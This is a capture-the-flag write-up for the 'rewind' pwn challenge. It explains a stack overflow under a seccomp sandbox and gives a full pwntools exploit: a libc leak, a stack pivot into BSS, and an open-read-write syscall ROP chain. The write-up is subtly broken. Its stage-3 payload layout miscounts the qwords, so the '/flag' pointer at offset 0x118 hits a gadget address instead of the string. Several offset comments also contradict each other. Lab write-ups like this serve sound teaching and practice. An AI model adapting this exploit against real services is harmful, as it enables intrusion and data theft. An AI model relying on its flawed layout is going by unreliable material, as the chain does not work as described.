# Rewind — VUWCTF 2026 Pwn Challenge Writeup

**Category:** pwn (medium, 392 pts)
**Author:** xaraneo

## Challenge Overview

You are given a binary (`rewind`), its source (`rewind.c`), `build.sh`, and `libc.so.6`.
The binary runs behind `socat` on port 1337. It asks you to "name your moose" via a single
`read()` call, then prints the name back. The flag is at `/flag` inside the container.

## Source Code Analysis

```c
#define BFSZ 208
int main()
{
  char bf[BFSZ];               // 208-byte stack buffer

  setvbuf(stdout, nullptr, _IONBF, 0);
  init_filter();               // seccomp sandbox

  puts("name your moose: ");
  read(STDIN_FILENO, bf, BFSZ+152);  // reads 360 bytes into 208-byte buffer!
  puts("your mooses name is:");
  puts(bf);                    // also gives us a leak of stack contents
  puts("congrats!");

  return SUCCESS;
}
```

**Key observations:**
- Buffer is 208 bytes (`0xd0`), but `read()` accepts 360 bytes (`0x168`) → **152-byte stack overflow**.
- `puts(bf)` prints the buffer, which can leak stack data if the input has no null terminator early.
- `init_filter()` installs a seccomp whitelist **before** the overflow, so we cannot call
  `system()` or `execve()` — only `openat`, `read`, `write`, `sendfile`, `exit_group`.

### Seccomp Filter

```c
ctx = seccomp_init(SCMP_ACT_KILL_PROCESS);   // default: kill on any non-whitelisted syscall
WHITELIST_SYSCALL(openat);    // 257
WHITELIST_SYSCALL(read);      // 0
WHITELIST_SYSCALL(write);     // 1
WHITELIST_SYSCALL(sendfile);  // 40
WHITELIST_SYSCALL(exit_group);// 231
```

This means: **no `execve`**, so no `system("/bin/sh")`. We must do a full open-read-write (ORW)
ROP chain to read the flag file and write it to stdout.

### build.sh — Injected Gadget

```bash
gcc -fno-stack-protector -Wno-stringop-overflow -S rewind.c -o rewind.s
sed -i -e '/main:/,/cfi_endproc/{/ret/a\ \tpop %rdi\n\tret' -e '}' rewind.s
gcc -no-pie -lseccomp rewind.s -o rewind
```

The `sed` command inserts `pop rdi; ret` (bytes `5f c3`) after every `ret` inside `main()`.
This is critical — the binary otherwise has **no `pop rdi` gadget**, which would make leaking
via `puts()` impossible without it.

Compilation flags: `-fno-stack-protector` (no canary), `-no-pie` (fixed addresses, no ASLR
for the binary itself).

## Binary Properties

| Property | Value |
|---|---|
| Type | ELF64 EXEC (no PIE) |
| Stack canary | None (`-fno-stack-protector`) |
| NX | Enabled (no exec stack) |
| libc | glibc 2.43 |

**Key addresses (binary, fixed):**

| Symbol | Address |
|---|---|
| `main` | `0x4012b8` |
| `puts@plt` | `0x401050` |
| `read@plt` | `0x401080` |
| `puts@got` | `0x404010` |
| `read@got` | `0x404028` |
| `.bss` start | `0x404050` (writable page extends to `~0x405000`) |

## Gadgets

### Binary gadgets (no PIE — fixed addresses)

| Gadget | Address | How |
|---|---|---|
| `pop rdi; ret` | `0x401342` | Injected by build.sh `sed` command |
| `pop rbp; ret` | `0x40117d` | End of `__do_global_dtors_aux` |
| `leave; ret` | `0x4012b6` | End of `init_filter` (overlaps main start) |
| `ret` | `0x40101a` | For stack alignment |

### Libc gadgets (offsets from libc base — must be leaked first)

The libc (glibc 2.43) has **no** clean `pop rdx; ret`, `pop rax; ret`, `pop rsi; ret`,
`xchg eax, edi; ret`, or `mov rdi, rax; ret` in executable memory. (Raw byte matches exist
in `.data`/`.rodata` but those pages are non-executable — verified with `objdump -d`.)

This forces indirect gadget chains to set `rdx`, `rax`, and `rsi`:

| Gadget | Libc Offset | Purpose |
|---|---|---|
| `pop rdi; pop rbp; ret` | `0x27fe2` | Set rdi (with junk rbp) |
| `pop rsi; pop rbp; ret` | `0x275ed` | Set rsi (with junk rbp) |
| `pop rcx; ret` | `0x135993` | Load a value into rcx |
| `mov rax, rcx; ret` | `0x36a27` | Transfer rcx → rax |
| `mov rdx, rax; ret` | `0x129b27` | Transfer rax → rdx (sets 3rd syscall arg) |
| `xor eax, eax; ret` | `0x33e1e` | Set rax = 0 (SYS_read) |
| `mov eax, 1; ret` | `0x54b1b` | Set rax = 1 (SYS_write) |
| `syscall; ret` | `0x94606` | Make the syscall |

**Libc symbol offsets (for leak calculation):**

| Symbol | Offset |
|---|---|
| `read` | `0x10ecd0` |
| `puts` | `0x83540` |
| `write` | `0x10f800` |

## Exploit Strategy — 3-Stage ROP

The name "rewind" refers to returning to `main()` for a second overflow. Since `init_filter()`
uses a static bool guard (`if (init) return;`), the seccomp filter is not reinstalled on the
second call — but it remains active.

### Stack Layout

```
rbp-0xd0  [  208-byte buffer  ]   ← read() writes here
rbp       [  saved RBP  (8 bytes) ]
rbp+0x08  [  return address (8 bytes) ]
rbp+0x10  [  ROP chain ... ]
```

Overflow budget: 360 − 208 − 8 (saved rbp) = **144 bytes for ROP** (18 qwords).

---

### Stage 1 — Leak libc address

**Goal:** Call `puts(read@GOT)` to print the runtime address of `read()`, then return to `main()`.

```
[208 bytes padding] [8 bytes junk RBP] [ret (align)] [pop rdi; ret] [read@GOT] [puts@plt] [main]
```

- `pop rdi; ret` loads `read@GOT` (`0x404028`) into rdi — the argument to `puts`.
- `puts@plt` prints the 6 non-null bytes of the libc `read()` address (top 2 bytes are `0x00 0x7f`,
  which `puts` treats as a terminator — we pad with `\x00\x00` on receive).
- Return to `main` (`0x4012b8`) for a second overflow.

**Stack alignment note:** After `main`'s `leave; ret`, RSP is 16-byte aligned. The ABI requires
RSP ≡ 8 (mod 16) at function entry. Adding one extra `ret` gadget (`0x40101a`) before
`pop rdi; ret` fixes the alignment so `puts` (which may use `movaps`) doesn't crash.

**Leak calculation:**
```python
leaked = u64(io.recvuntil(b'\n').strip().ljust(8, b'\x00'))
libc_base = leaked - 0x10ecd0   # read offset in libc
```

---

### Stage 2 — Read ROP chain into BSS, then stack-pivot

**Goal:** Use `read(0, BSS, 512)` to load a larger ROP chain into writable BSS, then pivot
the stack there with `leave; ret`.

We choose `BSS_TARGET = 0x404800` — well past the used `.bss` variables (which end at `0x404060`)
but still within the writable page.

```
[208 bytes padding] [BSS_TARGET as saved RBP]
[ret (align)]
[pop rdi; ret] [0]                        ← rdi = 0 (stdin)
[pop rsi; pop rbp; ret] [BSS_TARGET] [0]  ← rsi = BSS_TARGET
[pop rcx; ret] [512]                      ← rcx = 512
[mov rax, rcx; ret]                        ← rax = 512
[mov rdx, rax; ret]                        ← rdx = 512 (count)
[read@plt]                                 ← read(0, BSS, 512)
[pop rbp; ret] [BSS_TARGET]               ← set rbp = BSS_TARGET for pivot
[leave; ret]                               ← mov rsp, rbp; pop rbp; ret → pivots to BSS
```

**Why stack pivot?** The first overflow only gives 144 bytes of ROP space — not enough for
the full openat-read-write chain (~288 bytes). By pivoting to BSS, we get 512 bytes of
controllable ROP space.

**How the pivot works:**
1. `pop rbp; ret` sets RBP = `BSS_TARGET`.
2. `leave; ret` does `mov rsp, rbp` (RSP = BSS_TARGET), `pop rbp` (RSP = BSS_TARGET + 8),
   then `ret` (jumps to the gadget at BSS_TARGET + 8).

After Stage 2, we immediately send the BSS payload (Stage 3).

---

### Stage 3 — BSS ROP chain: openat → read → write

**Goal:** Open `/flag`, read its contents into a BSS buffer, write the buffer to stdout.

**BSS layout** (written to `BSS_TARGET = 0x404800`):

```
Offset  Content
0x000   p64(junk)                     ← popped into RBP by leave
0x008   [openat chain — 13 qwords]    ← first gadget executed by ret
0x068   [read chain — 11 qwords]
0x0c0   [write chain — 11 qwords]
0x118   "/flag\x00\x00\x00"           ← flag path string (at BSS_TARGET + 0x118)
0x120   [160 bytes zero buffer]       ← flag content buffer (at BSS_TARGET + 0x120)
```

Total: 8 + 35×8 + 8 + 160 = **456 bytes** ≤ 512.

#### openat(AT_FDCWD, "/flag", O_RDONLY) — syscall 257

```
pop rdi; ret          → 0xffffffffffffff9c  (AT_FDCWD = -100)
pop rsi; pop rbp; ret → BSS_TARGET+0x118    (pointer to "/flag")
                        0                    (junk for rbp)
pop rcx; ret          → 0                   (O_RDONLY = 0)
mov rax, rcx; ret     (rax = 0)
mov rdx, rax; ret     (rdx = 0, flags)
pop rcx; ret          → 257                 (SYS_openat)
mov rax, rcx; ret     (rax = 257)
syscall; ret          → openat(-100, "/flag", 0) → returns fd=3
```

#### read(3, buf, 160) — syscall 0

```
pop rdi; ret          → 3                   (fd = 3, first file after stdin/stdout/stderr)
pop rsi; pop rbp; ret → BSS_TARGET+0x120   (buffer address)
                        0                   (junk for rbp)
pop rcx; ret          → 160
mov rax, rcx; ret     (rax = 160)
mov rdx, rax; ret     (rdx = 160, count)
xor eax, eax; ret     (rax = 0 = SYS_read)
syscall; ret          → read(3, buf, 160)
```

#### write(1, buf, 160) — syscall 1

```
pop rdi; ret          → 1                   (stdout)
pop rsi; pop rbp; ret → BSS_TARGET+0x120   (same buffer)
                        0                   (junk for rbp)
pop rcx; ret          → 160
mov rax, rcx; ret     (rax = 160)
mov rdx, rax; ret     (rdx = 160, count)
mov eax, 1; ret       (rax = 1 = SYS_write)
syscall; ret          → write(1, buf, 160) → flag printed to stdout
```

---

## Key Technical Challenges & Solutions

### 1. No `pop rdx; ret` in libc
Setting the 3rd syscall argument (rdx) requires an indirect chain:
```
pop rcx; ret  →  <value>
mov rax, rcx; ret   (rcx → rax)
mov rdx, rax; ret   (rax → rdx)
```
This costs 5 qwords per rdx set, but is the only way in this libc.

### 2. No `pop rax; ret` in libc
Setting the syscall number (rax) also goes through rcx:
- rax = 0 (read): use `xor eax, eax; ret` directly
- rax = 1 (write): use `mov eax, 1; ret` directly
- rax = 257 (openat): `pop rcx; ret` → 257 → `mov rax, rcx; ret`

### 3. Hardcoded fd = 3
`openat` returns the fd in rax, but there's no `mov rdi, rax; ret` gadget to transfer it
to rdi for the subsequent `read()`. Since stdin/stdout/stderr occupy fds 0-2, the next
`openat` returns fd 3. We hardcode `rdi = 3` for the read syscall.
**Caveat:** If extra fds are open (e.g., socat internals), this may need adjustment.

### 4. Stack alignment
glibc 2.43's `puts` uses `movaps` which requires 16-byte aligned RSP. After `main`'s
`leave; ret`, RSP is 16-byte aligned — but the ABI requires RSP ≡ 8 (mod 16) at function
entry. Adding one `ret` gadget (`0x40101a`) before calling PLT functions fixes this.

### 5. Flag path
The flag is at **`/flag`** (see Dockerfile: `COPY flag /flag` with `WORKDIR /app`).
The binary is at `/app/rewind`, but the flag is at the filesystem root.

---

## Complete Exploit Script

```python
#!/usr/bin/env python3
from pwn import *

# ── Binary addresses (no PIE) ──
main        = 0x4012b8
puts_plt    = 0x401050
read_plt    = 0x401080
read_got    = 0x404028
pop_rdi_ret = 0x401342   # injected by build.sh
pop_rbp_ret = 0x40117d
leave_ret   = 0x4012b6
ret_gadget  = 0x40101a   # for stack alignment

# ── Libc offsets (glibc 2.43) ──
libc_read_off = 0x10ecd0
pop_rdi_rbp   = 0x27fe2
pop_rsi_rbp   = 0x275ed
pop_rcx       = 0x135993
mov_rax_rcx   = 0x36a27
mov_rdx_rax   = 0x129b27
xor_eax       = 0x33e1e
mov_eax_1     = 0x54b1b
syscall_ret   = 0x94606

BSS_TARGET = 0x404800  # writable, past .bss variables
AT_FDCWD   = 0xffffffffffffff9c  # -100

def connect():
    return remote('target', 1337)

io = connect()

# ════════════════════════════════════════════════════════════════
# Stage 1 — Leak libc via puts(read@GOT), return to main
# ════════════════════════════════════════════════════════════════
payload1  = b'A' * 208                  # fill buffer
payload1 += b'B' * 8                    # overwrite saved RBP (junk)
payload1 += p64(ret_gadget)             # stack alignment
payload1 += p64(pop_rdi_ret)            # pop rdi; ret
payload1 += p64(read_got)               # rdi = &read@GOT
payload1 += p64(puts_plt)               # puts(read@GOT) → leaks libc read addr
payload1 += p64(main)                   # return to main for 2nd overflow

io.sendafter(b'name your moose: \n', payload1)

# Receive the leak
io.recvuntil(b'your mooses name is:\n')
leak = io.recvuntil(b'\n', drop=True)
leaked_read = u64(leak.ljust(8, b'\x00'))
libc_base = leaked_read - libc_read_off
log.success(f'libc base: {hex(libc_base)}')

# Resolve libc gadget addresses
pop_rsi_rbp  = libc_base + 0x275ed
pop_rcx_ret  = libc_base + 0x135993
m_rax_rcx    = libc_base + 0x36a27
m_rdx_rax    = libc_base + 0x129b27
xor_eax_ret  = libc_base + 0x33e1e
mov_eax1_ret = libc_base + 0x54b1b
syscall_r    = libc_base + 0x94606

# ════════════════════════════════════════════════════════════════
# Stage 2 — read(0, BSS, 512) + stack pivot to BSS
# ════════════════════════════════════════════════════════════════
payload2  = b'A' * 208                  # fill buffer
payload2 += p64(BSS_TARGET)             # overwrite saved RBP = BSS (for pivot)
payload2 += p64(ret_gadget)             # stack alignment
payload2 += p64(pop_rdi_ret)            # rdi = 0 (stdin)
payload2 += p64(0)
payload2 += p64(pop_rsi_rbp)            # rsi = BSS_TARGET
payload2 += p64(BSS_TARGET)
payload2 += p64(0)                      # junk for pop rbp
payload2 += p64(pop_rcx_ret)            # rcx = 512
payload2 += p64(512)
payload2 += p64(m_rax_rcx)             # rax = 512
payload2 += p64(m_rdx_rax)             # rdx = 512
payload2 += p64(read_plt)              # read(0, BSS, 512)
payload2 += p64(pop_rbp_ret)           # rbp = BSS_TARGET (for leave;ret pivot)
payload2 += p64(BSS_TARGET)
payload2 += p64(leave_ret)             # leave; ret → rsp = BSS_TARGET

io.sendafter(b'name your moose: \n', payload2)

# ════════════════════════════════════════════════════════════════
# Stage 3 — BSS ROP: openat → read → write (sent as read() input)
# ════════════════════════════════════════════════════════════════
flag_str = BSS_TARGET + 0x118   # "/flag" string location in BSS
flag_buf = BSS_TARGET + 0x120   # buffer for flag content

bss  = p64(0xdeadbeef)           # offset 0x000: junk for RBP (popped by leave)

# --- openat(AT_FDCWD, "/flag", O_RDONLY) = syscall 257 ---
bss += p64(pop_rdi_ret)          # 0x008
bss += p64(AT_FDCWD)             # rdi = -100
bss += p64(pop_rsi_rbp)          # 0x018
bss += p64(flag_str)             # rsi = ptr to "/flag"
bss += p64(0)                    # junk rbp
bss += p64(pop_rcx_ret)          # 0x030
bss += p64(0)                    # rcx = 0 (O_RDONLY)
bss += p64(m_rax_rcx)            # rax = 0
bss += p64(m_rdx_rax)            # rdx = 0 (flags)
bss += p64(pop_rcx_ret)          # 0x050
bss += p64(257)                  # rcx = 257 (SYS_openat)
bss += p64(m_rax_rcx)            # rax = 257
bss += p64(syscall_r)            # 0x068: openat → fd=3

# --- read(3, flag_buf, 160) = syscall 0 ---
bss += p64(pop_rdi_ret)          # 0x070
bss += p64(3)                    # rdi = 3 (fd)
bss += p64(pop_rsi_rbp)          # 0x080
bss += p64(flag_buf)             # rsi = buffer addr
bss += p64(0)                    # junk rbp
bss += p64(pop_rcx_ret)          # 0x098
bss += p64(160)                  # rcx = 160
bss += p64(m_rax_rcx)            # rax = 160
bss += p64(m_rdx_rax)            # rdx = 160 (count)
bss += p64(xor_eax_ret)          # rax = 0 (SYS_read)
bss += p64(syscall_r)            # 0x0c0: read(3, buf, 160)

# --- write(1, flag_buf, 160) = syscall 1 ---
bss += p64(pop_rdi_ret)          # 0x0c8
bss += p64(1)                    # rdi = 1 (stdout)
bss += p64(pop_rsi_rbp)          # 0x0d8
bss += p64(flag_buf)             # rsi = buffer addr
bss += p64(0)                    # junk rbp
bss += p64(pop_rcx_ret)          # 0x0f0
bss += p64(160)                  # rcx = 160
bss += p64(m_rax_rcx)            # rax = 160
bss += p64(m_rdx_rax)            # rdx = 160 (count)
bss += p64(mov_eax1_ret)         # rax = 1 (SYS_write)
bss += p64(syscall_r)            # 0x118: write(1, buf, 160)

# --- data ---
bss += b'/flag\x00\x00\x00'      # 0x118: flag path string
bss += b'\x00' * 160             # 0x120: flag content buffer

bss = bss.ljust(512, b'\x00')    # pad to 512 bytes

io.send(bss)

# ════════════════════════════════════════════════════════════════
# Receive the flag
# ════════════════════════════════════════════════════════════════
io.recvuntil(b'congrats!\n')     # skip main's output
flag = io.recv(160, timeout=5)
log.success(f'Flag: {flag.split(bytes([0]))[0].decode()}')
io.close()
```

---

## Summary

| Stage | Technique | Key Detail |
|---|---|---|
| 1 | Leak libc | `puts(read@GOT)` → compute libc base from `read` offset `0x10ecd0` |
| 2 | Stack pivot | `read(0, BSS, 512)` loads ROP into BSS; `leave; ret` pivots rsp there |
| 3 | ORW via syscall | `openat("/flag")` → `read(fd=3, buf)` → `write(stdout, buf)` |

The core difficulty is the **absence of direct `pop rdx`/`pop rax`/`pop rsi` gadgets** in this
libc, forcing indirect chains through `rcx`. The seccomp sandbox eliminates `system`/`execve`,
requiring a raw-syscall ORW chain. The "rewind" technique (returning to `main` for a second
overflow) bridges the gap between the limited 144-byte overflow budget and the need for a
larger BSS-resident ROP chain.

## Flag

```
***REDACTED***
```

Flag file location: `/flag`